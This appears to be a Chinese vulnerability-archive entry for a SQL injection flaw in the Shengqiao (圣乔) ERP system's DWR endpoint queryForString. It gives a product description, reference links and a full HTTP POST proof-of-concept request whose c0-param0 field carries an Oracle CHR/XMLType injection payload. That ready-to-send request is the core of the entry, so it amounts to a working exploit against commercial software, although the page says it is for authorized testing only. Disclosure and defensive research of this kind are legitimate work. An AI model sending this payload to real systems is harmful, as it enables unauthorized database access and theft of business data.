---
title: 圣乔ERP系统 /erp/dwr/call/plaincall/NamedParameterSingleRowQueryConvertor.queryForString.dwr SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 圣乔ERP系统
published: '2024-12-06'
poc: Public
language: http
source: https://gobysec.net/updates#Shengqiao
biupoc_url: https://poc.biu.life/ti/B_mR9n99RTDz2hC30aSi2k17pp4KRdHE7ytrPpF9JnGtIolb-ruaRvCoIYw_S5woIZeqc6ESfmDe-J3kk2wivB84GLrmjgYKNMTRJB9BIrZ9ZH7cBuqnFRyo_rlDS2anbYWX_3nD6ySW-lvNHwpOtdliaz9bJLu_G13mhdD2hWS7hrc
references:
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FqueryForString%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FSingleRowQueryConvertor%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3550682.html
- https://cn-sec.com/archives/3589990.html
- https://ddpoc.com/DVB-2024-8526.html
- https://www.h3c.com/cn/d_202502/2352259_30003_0.htm
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FqueryForString%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://algora.io/claims/cTuWnXkFm6NDq3U5
---

# 圣乔ERP系统 /erp/dwr/call/plaincall/NamedParameterSingleRowQueryConvertor.queryForString.dwr SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/B_mR9n99RTDz2hC30aSi2k17pp4KRdHE7ytrPpF9JnGtIolb-ruaRvCoIYw_S5woIZeqc6ESfmDe-J3kk2wivB84GLrmjgYKNMTRJB9BIrZ9ZH7cBuqnFRyo_rlDS2anbYWX_3nD6ySW-lvNHwpOtdliaz9bJLu_G13mhdD2hWS7hrc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：圣乔ERP系统
- **收录日期**：2024-12-06
- **PoC 状态**：Public

## 描述

圣乔ERP系统是杭州圣乔科技有限公司开发的一款企业级管理软件，旨在为企业提供一套全面、集成化的管理解决方案，帮助企业实现资源的优化配置和高效利用。该系统集成了财务、人力资源、生产、销售、供应链等多个业务模块，实现了企业内外部信息的无缝连接和实时共享。适用于各种规模的企业，特别是需要实现资源优化配置、提高运营效率和管理水平的企业。圣乔 ERP系统 /erp/dwr/call/plaincall/NamedParameterSingleRowQueryConvertor.queryForString.dwr 接口存在SQL注入漏洞，攻击者可以通过构造恶意请求，执行任意SQL语句，进而可能导致敏感信息泄露或系统被控制。

## PoC

```http
POST /erp/dwr/call/plaincall/NamedParameterSingleRowQueryConvertor.queryForString.dwr HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36
Accept: */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Content-Type: application/x-www-form-urlencoded; charset=utf-8
Connection: close
 
c0-id=0
batchId=0
callCount=1
c0-param1=Object_Object:{}
page=/erp/dwr/test/NamedParameterSingleRowQueryConvertor
httpSessionId=47CA299619667847F1BB450454E6C2D4
scriptSessionId=F3F037EB7A5102043AD4CEB47EB17A7275
c0-scriptName=NamedParameterSingleRowQueryConvertor
c0-methodName=queryForString
c0-param0=(SELECT UPPER(XMLType(CHR(60)||CHR(58)||CHR(113)||CHR(106)||CHR(122)||CHR(122)||CHR(113)||(SELECT (CASE WHEN (99=99) THEN 1 ELSE 0 END) FROM DUAL)||CHR(113)||CHR(118)||CHR(122)||CHR(118)||CHR(113)||CHR(62))) FROM DUAL)
```

独立文件：[`pocs/2024/2024_圣乔erp系统-erp-dwr-call-plaincall-namedparametersinglerowqueryconvertor-queryforstring-dwr-sq.http`](../../pocs/2024/2024_圣乔erp系统-erp-dwr-call-plaincall-namedparametersinglerowqueryconvertor-queryforstring-dwr-sq.http)


## 参考链接

- 来源：https://gobysec.net/updates#Shengqiao
- https://github.com/Sec-Fork/POC-20250106/blob/main/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FqueryForString%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FSingleRowQueryConvertor%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3550682.html
- https://cn-sec.com/archives/3589990.html
- https://ddpoc.com/DVB-2024-8526.html
- https://www.h3c.com/cn/d_202502/2352259_30003_0.htm
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%9C%A3%E4%B9%94ERP/%E5%9C%A3%E4%B9%94ERP%E7%B3%BB%E7%BB%9FqueryForString%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://algora.io/claims/cTuWnXkFm6NDq3U5
